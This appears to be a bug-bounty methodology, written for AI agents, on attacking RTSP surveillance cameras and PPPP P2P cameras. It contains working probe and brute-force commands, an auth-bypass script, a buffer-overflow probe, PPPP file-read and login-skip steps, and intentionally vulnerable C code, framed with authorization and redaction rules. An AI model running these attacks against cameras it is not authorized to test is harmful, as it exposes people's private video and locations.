---
technology: "Real Time Streaming Protocol (RTSP)"
kind: bug-bounty-methodology
audience: ai-agent
family: network-services
version: 1.1 (upstream-only new unit)
source: "rewritten from HackTricks (src/network-services-pentesting/554-8554-pentesting-rtsp.md; src/network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md), CC BY-NC 4.0, accessed 2026-11-13; enriched to the methodology standard 2026-12-02"
status: upstream-only
last-refresh: 2026-12-02
provenance: "upstream-only: zero corpus evidence by design — methodology built from the upstream reference and primary sources. Verified 2026-11-13 against: RFC 2326/7826 (methods OPTIONS/DESCRIBE/SETUP/PLAY, SDP response to DESCRIBE, 401 + WWW-Authenticate Basic/Digest); nmap.org nsedoc rtsp-url-brute (DESCRIBE per dictionary URL, args urlfile/threads, brute+intrusive categories); FFmpeg ffplay -rtsp_transport tcp; palant.info LookCam analysis for all PPPP/CS2 specifics (UDP/32100 MSG_HELLO plaintext F1 00 00 00; PREFIX-######-CCCCC IDs with BHCC/FHBB/GHBB prefixes; 22-letter verifier ≈5.15M combos; no server rate limiting per Marrapese DEF CON 28; P2P_Proprietary_Encrypt 4-byte effective key; PPPP_CRCEnc repeating-XOR keystream; unenforced LoginDev/pwd; DownloadFile arbitrary read; searchWiFiList → /tmp/wifi_scan.txt; 256-byte cmd overflow without canary/NX/ASLR; api.l040z.com cleartext cloud, device-ID-only auth); pmarrapese/iot lansearch for LAN discovery; Cameradar and rtsp_authgrinder named from their upstream repos. Companion overview: [[rtsp|RTSP]].
Enrichment 2026-12-02 (expanded to the fastapi-bug-bounty standard; additions-first, no prior section removed): current-year RTSP access-control advisories verified at NVD/Tenable/SentinelOne — CVE-2026-35903 (Mercury MIPC252W, RTSP Digest validated only on session establishment then skipped on later requests → session-parameter replay, CVSS 9.8), CVE-2026-12527 (V380 unauthenticated RTSP media pull), CVE-2026-26340 (Tattile Smart+/Vega/Basic RTSP exposed with no auth), CVE-2026-19749 (Tenda CH7/CP7 missing RTSP/ONVIF auth); Live555 CVE-2026-38998 (use-after-free in the TCP read handler reached via crafted RTSP and HTTP requests → DoS) and CVE-2026-1200 (segfault in increaseBufferTo, possible RCE in server context) per Red Hat/NVD, with CVE-2018-4013 (RTSP-over-HTTP header stack overflow) as one-line legacy context; GStreamer CVE-2026-85150 (NULL-deref in gst_rtsp_message_parse_auth_credentials Digest parsing, affects gstrtspsrc/rtspclientsink clients and gst-rtsp-server) and CVE-2026-125712 (RTCP SDES OOB read) per GStreamer security advisories; RTSP-over-HTTP tunneling (GET+POST to one URL bound by x-sessioncookie, commonly on TCP/80/8080) per FFmpeg/RidgeRun docs; ONVIF WS-Discovery (SOAP Probe to multicast 239.255.255.250 UDP/3702, device-service address in reply) and the Dahua ONVIF credential-replay class per Nozomi Networks; Cameradar mechanics (nmap/masscan discovery, -r routes / -c credentials dictionaries, --framecheck RTP validation to kill false-positive 200s, M3U output) and vendor path forms (Hikvision /Streaming/Channels/101, Dahua /cam/realmonitor?channel=1&subtype=0) per upstream repo and vendor references; palant.info PPPP overview (2025-11-05) corroborating UDP/32108 LAN broadcast (MSG_LAN_SEARCH) vs UDP/32100 rendezvous, CS2 22-letter verifier, expanded prefix map, ≈540,672 effective P2P_Proprietary keys, protocol variants (CS2/iLnk/Yi/AJCloud); legacy PPPP CVEs CVE-2019-11219 (iLnk verifier algorithm → ID enumeration), CVE-2019-11220 (MITM), CVE-2020-9525/9526 (CS2 P2P) as one-line context. All examples use TARGET_IP/ATTACKER_IP/198.51.100.0/24 placeholders."
---

# RTSP bug bounty methodology

Target model: an RTSP endpoint on TCP/554 or 8554 (camera, NVR, encoder). End states, in order of likelihood: unauthenticated stream access (200 on DESCRIBE), stream access with recovered credentials (401 → Basic/Digest attack), and — on the same estate — PPPP (CS2) devices reachable from anywhere by device ID with no real authentication. Credential and path testing stays within the authorized scope; cameras record people.

**The single most productive sentence in this methodology:** on a camera, *access to the stream is the finding* — there is no object graph to pivot through, no tenant to escalate across. A rendered frame of someone's living room is Critical on its own. That collapses the whole engagement to four questions: is the path open, is the credential weak, does the auth gate actually cover every verb, and is there a second (P2P) door that ignores all of the above.

### Where the money is (triage priority)

Work these in order on a fresh target. The first three pay out on the majority of surveillance estates; the memory-safety and P2P rows are where a hard target still breaks.

| Priority | Class | Typical RTSP shape | Typical severity |
|---|---|---|---|
| 1 | Unauthenticated stream (missing auth) | `DESCRIBE`/`SETUP`/`PLAY` returns 200 + SDP with no credentials — CVE-2026-26340, CVE-2026-12527, CVE-2026-19749 class | High–Critical |
| 2 | Default / weak credentials | 401 `Basic`, vendor default pair accepted (no lockout by design) | High–Critical |
| 3 | Auth-gate divergence | `DESCRIBE` gated but `SETUP`/`PLAY` open, or Digest validated once per session then skipped — CVE-2026-35903 class | High–Critical |
| 4 | Digest credential recovery | 401 Digest, dictionary word accepted (online-only) | High |
| 5 | PPPP rendezvous (UDP/32100) | device ID or LAN position → session with no login: file read, geolocation, RCE | Critical |
| 6 | Parser memory safety | over-length / malformed RTSP crashes or runs code in the server — Live555/GStreamer CVE class | Medium (DoS)–Critical (RCE) |
| 7 | RTSP-over-HTTP tunnel bypass | tunnel on TCP/80/8080 authenticates loosely or not at all where native 554 is gated | Medium–High |
| 8 | Cleartext exposure | Basic creds / media in the clear on a segment you can observe; ONVIF/P2P cloud control plane over plain HTTP | Low–Medium (hardening) |

## Triage table

| Surface | Gate | Pre-auth? | Payoff |
|---|---|---|---|
| OPTIONS method probe | 554/8554 reachable | yes | method map, server fingerprint — recon |
| DESCRIBE path brute | 554/8554 reachable | yes | valid stream URLs; 200 = open stream — Critical on surveillance |
| Basic auth credential test | 401 with `WWW-Authenticate: Basic` | yes (no lockout by design) | stream access — High/Critical |
| Digest auth credential test | 401 with Digest | online-only | stream access — High |
| PPPP rendezvous (UDP/32100) | device ID or LAN position | yes | session without any login → file read, geolocation, RCE — Critical |

## Phase 1 — fingerprint and method probe

Raw handshake first — it reveals auth posture in one packet and does not need any tool:

```bash
# Method map: reply carries "Public: ..." listing supported methods
printf 'OPTIONS rtsp://TARGET_IP:554 RTSP/1.0\r\nCSeq: 1\r\n\r\n' | nc -w 2 TARGET_IP 554

# Auth oracle: 200 = unauthenticated stream; 401 = WWW-Authenticate (note the scheme);
# 404/403 = wrong path. Double CRLF is mandatory — single-terminated requests often hang.
printf 'DESCRIBE rtsp://TARGET_IP:554 RTSP/1.0\r\nCSeq: 2\r\n\r\n' | nc -w 2 TARGET_IP 554
```

Expected shapes, and what each means:

```
RTSP/1.0 200 OK              # OPTIONS → read the Public: header
CSeq: 1
Public: OPTIONS, DESCRIBE, SETUP, TEARDOWN, PLAY, PAUSE, GET_PARAMETER

RTSP/1.0 401 Unauthorized    # DESCRIBE → scheme reveal
CSeq: 2
WWW-Authenticate: Digest realm="IP Camera", nonce="4e4f...", stale="FALSE"
# Basic instead of Digest here = offline-valid credential testing; Digest = online-only
```

A bare `200 OK` on `DESCRIBE` with an `application/sdp` body and no `Authorization` sent is already priority-1: an unauthenticated stream. Capture the full response verbatim — it is your diff baseline for every later probe.

```bash
# Version + banner sweep; rtsp-url-brute is the script that matters in the rtsp-* family
nmap -sV --script "rtsp-*" -p 554,8554 TARGET_IP
# rtsp-methods (OPTIONS) and rtsp-url-brute (DESCRIBE path brute) both live in that family
```

Decision points — the gate map is the whole product of this phase:

- **Banner → credential list.** Record the `Server:` banner (e.g. `Server: GStreamer RTSP server`, Hikvision/Dahua strings) → it names the vendor default-credential list to try first and the parser stack to match against the CVE table.
- **Scheme → attack mode.** `Basic` means Base64 you can validate offline-style with a self-computed header; `Digest` binds nonce/realm/URI and must be driven by a tool. Note the `realm` and whether `stale` is ever returned (a camera that never rotates the nonce is friendlier to a Digest grind).
- **Gate divergence is itself a finding.** Enforce-per-verb varies: a camera that 401s `DESCRIBE` but serves `SETUP`+`PLAY` without credentials hands you the stream if you skip the description step. Equally, firmware that validates the Digest response only when the *session* is established and then trusts the session parameters on later requests is the CVE-2026-35903 class — see Phase 3. Probe each verb independently rather than assuming the `DESCRIBE` result generalizes.

**Second doors to enumerate in the same pass.** Native 554/8554 is not the only way in:

```bash
# RTSP-over-HTTP tunnel: GET + POST to one URL, bound by x-sessioncookie, often on 80/8080
printf 'GET / HTTP/1.0\r\nx-sessioncookie: probe001\r\nAccept: application/x-rtsp-tunnelled\r\n\r\n' \
  | nc -w 2 TARGET_IP 80
# A 200 with Content-Type: application/x-rtsp-tunnelled marks a tunnel endpoint — test whether
# it enforces the same credentials as native 554 (it frequently does not).

# ONVIF WS-Discovery: devices answer a SOAP Probe on the local segment and return their
# device-service address, from which the RTSP media URI is derived.
nmap -sU -p 3702 --script broadcast-dropbox-listener TARGET_IP   # or a WS-Discovery Probe sender
```

ONVIF discovery is a multicast SOAP `Probe` to `239.255.255.250:3702/udp`; the reply carries the device service URL, and an authenticated ONVIF `GetStreamUri`/`GetProfiles` call returns the exact RTSP path — which closes most of Phase 2 without guessing. Credentials recovered against ONVIF frequently unlock RTSP on the same device (shared user store); the Dahua ONVIF credential-replay class is the cautionary example that these two planes are not independently hardened.

Evidence for Phase 1: the raw `OPTIONS` and `DESCRIBE` responses (headers verbatim), the `nmap -sV` banner, the per-verb gate table, and whether a tunnel or ONVIF surface exists. No stream has been pulled yet — this is all recon.

## Phase 2 — stream path discovery

Precondition: 554/8554 reachable, and the Phase 1 scheme known. If `DESCRIBE rtsp://TARGET_IP:554 RTSP/1.0` already returned 200 with SDP at the root, the path is empty — skip straight to Phase 4.

```bash
nmap -p 554 --script rtsp-url-brute TARGET_IP
# tune: --script-args rtsp-url-brute.urlfile=/path/rtsp-urls.txt,rtsp-url-brute.threads=8
```

Output shape: a `discovered:` section (paths answering 200) and an `other responses:` section where `401:` entries are valid paths behind credentials — those become the credential targets in phase 3. Feed vendor-specific dictionaries via `rtsp-url-brute.urlfile`.

**Vendor path forms beat a blind wordlist.** Once Phase 1 names the vendor, the path is usually deterministic, not guessable:

| Vendor | Main stream | Sub-stream | Notes |
|---|---|---|---|
| Hikvision | `/Streaming/Channels/101` | `/Streaming/Channels/102` | channel 2 main = `/201`; `ch<cc><s>` encoding |
| Dahua | `/cam/realmonitor?channel=1&subtype=0` | `&subtype=1` | query-string params, not a path segment |
| Axis | `/axis-media/media.amp` | `?streamprofile=...` | profile selects resolution |
| Generic / ONVIF | `/live.sdp`, `/live/ch00_0`, `/11`, `/h264`, `/media/video1` | varies | the `rtsp-url-brute` default list covers these |

Paths drift across firmware; treat the table as the first five guesses, not gospel. When ONVIF is reachable (Phase 1), `GetStreamUri` returns the exact path and makes guessing moot.

**Cameradar runs the whole loop, but read its false positives.** Cameradar discovers RTSP hosts (nmap by default, masscan as an alternative), then dictionary-attacks routes (`-r` for a custom route file) and credentials (`-c`), and emits a report plus an optional M3U of live streams:

```bash
cameradar -t TARGET_IP -r custom-routes.txt -c custom-creds.txt
```

The trap: some cameras answer `200 OK` to *any* route or credential. Cameradar's `--framecheck` validates each hit by confirming an actual RTP packet arrives before calling it a stream — turn it on, at the cost of latency per attempt. Without it, a report full of 200s may be all noise. Confirm every claimed route by pulling a frame in Phase 4; a 200 is a lead, a decoded frame is the finding.

Evidence for Phase 2: the discovered-vs-401 split (valid-open paths vs credentialed paths), the exact URI that will carry into Phase 4, and — if you used Cameradar — whether `--framecheck` was on. Record which paths were *confirmed* (RTP seen) versus merely 200.

## Phase 3 — authentication

Basic is a single self-computed header, so a five-line socket client validates candidates:

```python
import base64, socket
token = base64.b64encode(b"admin:1234").decode()
req = f"DESCRIBE rtsp://TARGET_IP:554 RTSP/1.0\r\nCSeq: 2\r\nAuthorization: Basic {token}\r\n\r\n"
s = socket.create_connection(("TARGET_IP", 554), timeout=3)
s.sendall(req.encode())
print(s.recv(1024))  # 200 = credential accepted; 401 = rejected; keep the response off the report screenshots
```

- Vendor default pairs first (admin/admin, admin/1234, root/blank and the vendor's own list), then dictionary attacks with rtsp_authgrinder (Basic and Digest) or Cameradar (path + credential dictionaries in one run, then GStreamer-based stream validation and thumbnails).
- Digest: do not hand-roll — the exchange binds nonce, realm, and URI; a wrong URI in the A2 hash rejects valid passwords. Pull the `realm` and `nonce` from the Phase 1 401, compute `HA1 = MD5(user:realm:pass)`, `HA2 = MD5(DESCRIBE:uri)`, `response = MD5(HA1:nonce:HA2)`, and send it back — but let the tool own this; one wrong field rejects a correct password and wastes the guess.
- No protocol-level lockout exists; bound your own rate and stop at the first hit.

**The session-reuse / gate-divergence bypass (highest-value auth bug, no password needed).** Some firmware validates the Digest `response` only on the request that *establishes* the session, then trusts the session parameters (CSeq/session continuity, or just the connection) on every later verb. Where that holds, you authenticate the cheap verb and ride the session into the stream — or, in the worst builds, send `SETUP`/`PLAY` with a syntactically-present-but-unverified `Authorization` header and get served. This is the CVE-2026-35903 class (Mercury MIPC252W, CVSS 9.8: the RTSP service stops checking the Digest response after login, so an attacker holding valid session parameters issues control commands without valid credentials). Probe it directly:

```python
import socket
# 1) Send DESCRIBE unauthenticated, note the 401 + nonce (Phase 1 already has this).
# 2) Send SETUP for a known path WITHOUT credentials, or with a junk Authorization line.
req = ("SETUP rtsp://TARGET_IP:554/live.sdp/trackID=0 RTSP/1.0\r\n"
       "CSeq: 3\r\nTransport: RTP/AVP/TCP;unicast;interleaved=0-1\r\n\r\n")
s = socket.create_connection(("TARGET_IP", 554), timeout=3)
s.sendall(req.encode())
print(s.recv(1024))   # 200 + Session: header here, on a camera that 401'd DESCRIBE, is the bypass
```

A `200 OK` with a `Session:` header on a verb that should have required auth — reached without ever computing a valid credential — is the finding, and it is Critical because it needs nothing from the attacker but reachability. Capture the paired responses: the 401 on `DESCRIBE` and the 200 on `SETUP`/`PLAY`, same connection, no `Authorization` that verifies.

**Noise and lockout reality.** RTSP has no account lockout, so a credential grind will not lock anyone out — but it *will* fill the device's logs and can wedge low-RAM firmware (each session allocates buffers). Keep credential testing to the vendor default list plus a short curated wordlist, serialized, and stop at the first accepted pair. A multi-thousand-word rockyou run against a camera is both noisy and often self-defeating as the device degrades. Evidence for Phase 3: the accepted credential pair (or "no weak credential found" as a falsifiable negative), the exact request that proved it, and the response — kept out of report screenshots that also show the live frame.

## Phase 4 — view and confirm impact

```bash
# TCP-interleaved RTP: avoids UDP delivery failures through firewalls/NAT
ffplay -rtsp_transport tcp rtsp://TARGET_IP:554/live.sdp
# authenticated: ffplay -rtsp_transport tcp "rtsp://admin:PASSWORD@TARGET_IP:554/live.sdp"
```

A rendered frame is the impact statement; a 200 without decodable media is a partial finding (path valid, stream dead or codec-gated).

**Capture one frame, not a recording.** The proof is a single still — grab it and stop, so you never store more of someone's private video than the report needs:

```bash
# one frame to disk, then exit; -frames:v 1 keeps it to a single image
ffmpeg -rtsp_transport tcp -i "rtsp://TARGET_IP:554/live.sdp" -frames:v 1 -y poc.png
```

Evidence for Phase 4: the one still (redact faces, license plates, screens, and anything identifying a bystander before it leaves your machine), the exact URI and auth state that produced it (open / default-cred / bypass), and the timestamp. Impact framing in the report is "a remote unauthenticated/low-effort attacker can watch this camera," with the redacted frame as proof — never a clip, never the raw stream. Delete the capture and any test session when done.

## Code-level failure modes — VULNERABLE vs SECURE

RTSP endpoints are overwhelmingly C/C++ firmware, and the field bugs cluster in two handlers: the auth check and the request parser. The patterns below are illustrative of the shapes that produce the findings above.

**Auth validated once per session, then trusted (the CVE-2026-35903 class).**

```c
/* VULNERABLE — Digest checked only when the session is created; later verbs ride the session */
int handle_request(session_t *s, rtsp_req_t *r) {
    if (r->method == SETUP && s->state == INIT) {
        if (!digest_ok(r->authorization, s->nonce))   /* checked here... */
            return send_401(s);
        s->state = READY;                             /* ...and never again */
    }
    /* PLAY/GET_PARAMETER/TEARDOWN: no re-check — a valid Session: id is treated as proof */
    return dispatch(s, r);
}

/* SECURE — every state-changing verb re-validates the credential, not just the session token */
int handle_request(session_t *s, rtsp_req_t *r) {
    if (method_requires_auth(r->method) &&
        !digest_ok(r->authorization, fresh_nonce(s)))  /* per-request, nonce rotates */
        return send_401(s);
    return dispatch(s, r);
}
```

**Gate attached to DESCRIBE but not to SETUP/PLAY.**

```c
/* VULNERABLE — only the description is protected; the media verbs are open */
if (r->method == DESCRIBE && !auth_ok(r)) return send_401(s);
return dispatch(s, r);          /* SETUP/PLAY reach dispatch() with no auth check */

/* SECURE — a single choke point covers every verb that exposes media or control */
if (method_exposes_media(r->method) && !auth_ok(r)) return send_401(s);
return dispatch(s, r);
```

**Unbounded copy of a request field (the parser-overflow class — Live555/GStreamer CVEs).**

```c
/* VULNERABLE — attacker-length header/URL into a fixed stack buffer, no bound */
char path[256];
strcpy(path, rtsp_request_uri(r));         /* >255 bytes overflows; no canary/NX on many builds */

/* SECURE — bounded copy, length validated before use */
char path[256];
if (strlen(uri) >= sizeof(path)) return send_400(s);
memcpy(path, uri, strlen(uri) + 1);
```

Test these from the wire with Phase 3's bypass probe, the per-verb gate map from Phase 1, and the single-request malformed-input probe in the memory-safety section below. When source or firmware is in scope, grep the RTSP handler for `strcpy`/`memcpy`/`sprintf` on request-derived strings and for an auth check that keys on session state rather than re-validating the credential.

## Phase 5 — PPPP (CS2) P2P cameras

When the camera exposes no RTSP to the internet, look for the P2P stack instead: UDP/32100 listeners on the estate, and PPPP-speaking mobile apps.

**LAN discovery** — devices answer an unencrypted search on local broadcast. The broadcast discovery port is **UDP/32108** (the `MSG_LAN_SEARCH` family), distinct from the **UDP/32100** rendezvous port the device uses to reach the vendor servers; use the reference lansearch script from the PPPP research tooling (pmarrapese/iot, `p2p/lansearch`). A device that answers a `32108` broadcast is on your segment and reachable without any ID.

**Fingerprint the rendezvous** — a `MSG_HELLO` to UDP/32100 starts with the fixed plaintext `F1 00 00 00`; a reply marks a PPPP server or device:

```bash
printf '\xf1\x00\x00\x00' | nc -u -w 2 TARGET_IP 32100 | xxd
```

**Get the infrastructure map** — decompile the Android/iOS/Windows client; the "init string" holds the obfuscated rendezvous/relay server IP lists and protocol keys (some apps embed dozens of init strings, one per OEM network). Extracting it converts a device ID into a reachable session: query the device's three rendezvous servers, UDP-punch or fall back to relay.

**Work the ID space** — format `PREFIX-######-CCCCC`: a 3+ character vendor prefix that maps to a rendezvous network, a six-digit (often sequential) serial, and a verifier. Prefixes are per-OEM and enumerable from the app: the LookCam family is `BHCC`/`FHBB`/`GHBB`; the wider CS2 ecosystem spans hundreds more (e.g. `EEEE`/`MMMM`/`PPPP`/`SSSS` for CamHi, `TUYASA` for Tuya, `TNPCHNA`/`TNPUSAC` for Yi/Kami, `VSTA`/`VSTB` for Eye4). Harvest beats guessing: IDs appear in app screenshots, support tickets, and as the onboarding AP's SSID. Otherwise guess `PREFIX` + serial and attack the verifier — for CS2 that is five letters from a 22-letter alphabet (no A/I/O/Q, ≈5.15M combos) with no server-side rate limiting reported; legacy iLnk networks use an A–F verifier whose algorithm is public (CVE-2019-11219), making those IDs directly enumerable. Distributed guessing is the documented threat-model gap.

**Exploit the unauthenticated control plane** (session established, authorized target):

1. Skip `{"cmd":"LoginDev",...}` entirely — firmware accepts operational commands without it, and per-command `pwd` fields go unchecked.
2. `{"cmd":"searchWiFiList"}` then `DownloadFile` on `/tmp/wifi_scan.txt` — the `iwlist` output (BSSIDs) survives on disk; submit the BSSIDs to an authorized geolocation service to demonstrate physical-location disclosure.
3. `DownloadFile` with arbitrary paths is a full file-read primitive — pull firmware/config artifacts through it.
4. Memory safety (lab only): an over-length JSON `cmd` (>255 bytes) overflows a 256-byte stack buffer in typical handlers; the analyzed builds ship without canary, NX, and ASLR, leaving a single-stage shellcode or ROP path on the device's ARM CPU. Verify per target — build settings vary across OEMs.
5. Cloud: the vendor endpoints are plain HTTP (recordings in hardcoded 5 MiB chunks), authenticated by device ID alone — knowing the ID is full access to stored footage, and a third party can enable collection for an ID that is not theirs. Report the ID-only authorization, not the endpoint traffic.

Evidence for Phase 5: the LAN-broadcast or rendezvous reply proving the device is reachable, the harvested or derived ID (not a live-enumerated victim's), and — for the control-plane steps — the single command/response pair that demonstrates the missing auth. Geolocation and file-read PoCs stop at *proof of capability* on the authorized device; do not pivot to arbitrary IDs.

## Phase 6 — parser memory safety (single-request, authorized)

Goal: on a target that survives Phases 1–4 (gated, non-default credentials), test whether the RTSP *parser* breaks before the auth check does. Many embedded RTSP stacks (Live555, GStreamer's `gst-rtsp-server`, and vendor forks) copy request-line, header, or SDP fields into fixed buffers before authenticating, so a malformed request is evaluated pre-auth. These are **DoS-by-default** and sometimes RCE; treat every one as potentially state-destroying and fire exactly one request, with the customer's explicit sign-off for availability-affecting tests.

```bash
# Over-length request URI — the classic header/URL overflow shape. ONE request, then observe.
python3 - <<'PY'
import socket
uri = "rtsp://TARGET_IP:554/" + "A"*4096
req = f"DESCRIBE {uri} RTSP/1.0\r\nCSeq: 1\r\n\r\n"
s = socket.create_connection(("TARGET_IP", 554), timeout=4)
s.sendall(req.encode())
try:    print(s.recv(256))      # clean 4xx = bounded; connection reset / silence = candidate crash
except Exception as e: print("no response:", e)
PY
```

Decision point: a clean `400`/`414` means the length is bounded (secure). A connection reset, a stalled worker, or a service that stops answering afterward is a candidate parser crash — stop, record it, and do **not** retry to "confirm" against production. The live technique here is matching the fingerprint to a known advisory rather than fuzzing a device into the ground:

- **Live555** (used across VLC-adjacent devices and countless cameras): CVE-2026-38998 is a use-after-free in the TCP read handler reached through crafted RTSP *and* HTTP requests (DoS); CVE-2026-1200 is a segfault in `increaseBufferTo` that Red Hat flags as possible RCE in a server context. One line of legacy context: CVE-2018-4013 was a stack overflow in Live555's RTSP-over-HTTP header parser — the reason the tunnel surface from Phase 1 is worth fingerprinting for version.
- **GStreamer**: CVE-2026-85150 is a NULL-pointer dereference in `gst_rtsp_message_parse_auth_credentials` (Digest auth-header parsing) reachable in both `gst-rtsp-server` and the client plugins (`gstrtspsrc`, `rtspclientsink`) — a crash triggered by a single malformed `WWW-Authenticate`/`Authorization` value, i.e. pre-credential. CVE-2026-125712 is an out-of-bounds read in the RTCP SDES parser reachable once media flows.

Evidence: the exact bytes sent, the observed response-or-silence, the server banner/version from Phase 1, and the advisory you matched. A version match plus a reproduced crash is the report; a version match alone is a well-grounded recommendation without the destructive step.

## Noise and scope discipline — what NOT to do at volume

Cameras are low-RAM devices that record people; the discipline here is sharper than on a web API.

- **No credential floods.** RTSP has no lockout, so a big wordlist will not lock an account — but it fills device logs and can exhaust session buffers until the camera degrades. Default list + short curated wordlist, serialized, stop at first hit.
- **No network-wide ID enumeration on the P2P plane.** Guessing verifiers against live rendezvous servers at scale is the exact abuse the research describes as the threat model — demonstrate the *capability* against an authorized device ID, do not sweep the ID space of strangers' cameras.
- **One request for memory-safety probes.** Parser crashes are availability events. Fire once, with explicit availability sign-off, and never loop to "confirm."
- **Never record the stream.** A single redacted still is the proof. Clips, continuous captures, and stored footage pulled via P2P `DownloadFile` beyond one proof artifact exceed what any finding needs and expose real people.
- **Stay on the authorized plane.** ONVIF, the RTSP-over-HTTP tunnel, and the PPPP cloud are separate surfaces with separate scope — confirm each is in scope before touching it; a device being in scope on 554 does not authorize its vendor cloud account.
- **Passive beats active where possible.** On a segment you are authorized to observe, tcpdump/mitmproxy shows whether Basic credentials and media cross the wire in cleartext without sending a single probe — the cleanest evidence for the CWE-319 class.

## Verified CVE quick table (weighted to current advisories)

Methods above are the product; this table exists to turn a Phase 1 banner into a named check. Verify the exact model/firmware against the primary advisory before relying on any row — camera CVEs are highly model-specific.

| Component | CVE | Problem (attacker view) | Live technique |
|---|---|---|---|
| Mercury MIPC252W (fw 1.0.5) | CVE-2026-35903 | RTSP Digest validated only at session establishment, then skipped — replay session parameters to issue commands without valid credentials (CVSS 9.8) | Phase 3 session-reuse bypass |
| Shenzhen V380 IP camera | CVE-2026-12527 | Broken authorization in the RTSP media pipeline → unauthenticated live-video pull | Phase 1/2 missing-auth DESCRIBE |
| Tattile Smart+/Vega/Basic (≤1.181.5) | CVE-2026-26340 | RTSP streams exposed with no authentication at all (CVSS-B 8.7) | Phase 1 unauthenticated 200 |
| Tenda CH7/CP7 and kin | CVE-2026-19749 | Missing authentication in the RTSP/ONVIF component; public exploit available | Phase 1 + ONVIF probe |
| Live555 streaming media | CVE-2026-38998 | Use-after-free in the TCP read handler via crafted RTSP/HTTP requests → DoS | Phase 6 single malformed request |
| Live555 (1.13 / fork) | CVE-2026-1200 | Segfault in `increaseBufferTo`; Red Hat notes possible RCE in server context | Phase 6, version-matched |
| GStreamer gst-rtsp | CVE-2026-85150 | NULL-deref in `gst_rtsp_message_parse_auth_credentials` (Digest header) → crash, pre-credential; hits server and `gstrtspsrc`/`rtspclientsink` | Phase 6 malformed auth header |
| GStreamer gst-plugins-base | CVE-2026-125712 | Out-of-bounds read in the RTCP SDES parser once media flows | Phase 4/6 once streaming |
| Live555 (legacy, one-line) | CVE-2018-4013 | Stack overflow in the RTSP-over-HTTP header parser | why Phase 1 fingerprints the tunnel |
| CS2 / iLnk PPPP (legacy, one-line) | CVE-2019-11219 / -11220, CVE-2020-9525/9526 | iLnk verifier algorithm enables ID enumeration; CS2 P2P MITM / info exposure | Phase 5 ID space + rendezvous |

Phase 1's banner turns this table into checks: a GStreamer RTSP server is a CVE-2026-85150 candidate the moment you see a malformed-auth crash; a Live555 banner gates Phase 6; a vendor string matching the top rows is a missing-auth or session-reuse check before you guess a single credential.

## Coverage closeout — falsifiable claims

Know when you are done, and be able to defend it. Frame coverage as claims you actively tried to *disprove*: a claim you attacked and could not break is evidence; a ticked checklist is not. Record the method, the request, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| An unauthenticated request reaches the stream | `DESCRIBE`, `SETUP`, and `PLAY` each return 401 without credentials (Phase 1 per-verb) |
| A default/weak credential is accepted | the vendor default list + curated wordlist all rejected (Phase 3) |
| The auth gate can be skipped via session reuse or verb divergence | every media/control verb re-validates the credential, not just the session (Phase 3, code pairs) |
| A second door (tunnel/ONVIF) is softer than native 554 | the RTSP-over-HTTP tunnel and ONVIF enforce the same credentials (Phase 1) |
| A single malformed request crashes or runs code in the parser | one over-length/malformed request yields a clean 4xx, and the version is not in the CVE table (Phase 6) |
| Credentials or media cross the wire in cleartext | the observed segment carries TLS, or you note plaintext as a deployment property (passive capture) |
| A PPPP/P2P door reaches the device regardless of RTSP posture | no `32108`/`32100` reply, and no app-derived ID resolves to a session (Phase 5) |

The claim you can rarely close from outside: plaintext-on-the-wire when TLS terminates upstream of the camera — name it as a deployment requirement on the customer, not a property of the device. And the honest negative is a finding-grade result: "every verb gated, no default credential, parser bounded, no P2P door in scope" is a defensible closeout, not an empty report.

## Tool mapping (in prose)

nmap NSE (`rtsp-url-brute`, `rtsp-methods`, and the `rtsp-*` family) for discovery; Cameradar (with `--framecheck` to validate RTP and kill false-positive 200s) for the full discover→attack→thumbnail loop; rtsp_authgrinder for bounded Basic/Digest credential testing; ffmpeg/ffplay for stream validation and single-frame PoC capture; netcat/xxd and a socket library for raw protocol work, the per-verb gate probe, and the memory-safety single-request test; a WS-Discovery sender plus any ONVIF client for the discovery/`GetStreamUri` path; tcpdump/mitmproxy for passive cleartext confirmation; the pmarrapese/iot lansearch script and any decompiler (for PPPP init strings) on the P2P side. Bug classes: CWE-798 (default/vendor credentials), CWE-287/CWE-306 (missing or unenforced authentication, incl. the session-reuse and verb-divergence bypasses), CWE-120/121 (the PPPP cmd overflow and RTSP parser overflows), CWE-416 (Live555 use-after-free), CWE-476 (GStreamer NULL-deref), CWE-319 (cleartext media, Basic creds, and P2P cloud control traffic), CWE-639 (device ID as the only capability).

## References

Primary specs and tooling:

- RFC 2326 — Real Time Streaming Protocol (RTSP 1.0): https://www.rfc-editor.org/rfc/rfc2326
- RFC 7826 — Real Time Streaming Protocol 2.0: https://www.rfc-editor.org/rfc/rfc7826
- nmap NSE `rtsp-url-brute`: https://nmap.org/nsedoc/scripts/rtsp-url-brute.html
- nmap NSE `rtsp-methods`: https://nmap.org/nsedoc/scripts/rtsp-methods.html
- Cameradar (routes/credentials dictionaries, `--framecheck` RTP validation, M3U output): https://github.com/Ullaakut/cameradar
- FFmpeg ffplay/ffmpeg (`-rtsp_transport tcp`): https://ffmpeg.org/ffmpeg-protocols.html#rtsp
- RTSP-over-HTTP tunneling (GET+POST bound by `x-sessioncookie`): https://developer.ridgerun.com/wiki/index.php/GstRtspSink_-_RTSP_over_HTTP_Tunneling

Vendor RTSP path references:

- RTSP URL reference by manufacturer (Hikvision `/Streaming/Channels/101`, Dahua `/cam/realmonitor?channel=1&subtype=0`): https://www.getscw.com/decoding/rtsp

Current-year access-control advisories:

- CVE-2026-35903 (Mercury MIPC252W RTSP Digest session-reuse bypass): https://nvd.nist.gov/vuln/detail/CVE-2026-35903 ; https://www.tenable.com/cve/CVE-2026-35903
- CVE-2026-12527 (V380 unauthenticated RTSP media pull): https://nvd.nist.gov/vuln/detail/CVE-2026-12527
- CVE-2026-26340 (Tattile Smart+/Vega/Basic RTSP exposed without auth): https://nvd.nist.gov/vuln/detail/CVE-2026-26340
- CVE-2026-19749 (Tenda CH7/CP7 missing RTSP/ONVIF auth): https://www.incibe.es/en/incibe-cert/early-warning/vulnerabilities/cve-2026-19749

Parser / memory-safety advisories:

- CVE-2026-38998 (Live555 TCP read-handler use-after-free via crafted RTSP/HTTP): https://www.rapid7.com/db/vulnerabilities/cve-2026-38998/
- CVE-2026-1200 (Live555 `increaseBufferTo` segfault, possible RCE): https://access.redhat.com/security/cve/CVE-2026-1200
- CVE-2026-85150 (GStreamer `gst_rtsp_message_parse_auth_credentials` NULL-deref): https://www.rapid7.com/db/vulnerabilities/cve-2026-85150/ ; GStreamer security center: https://gstreamer.freedesktop.org/security/
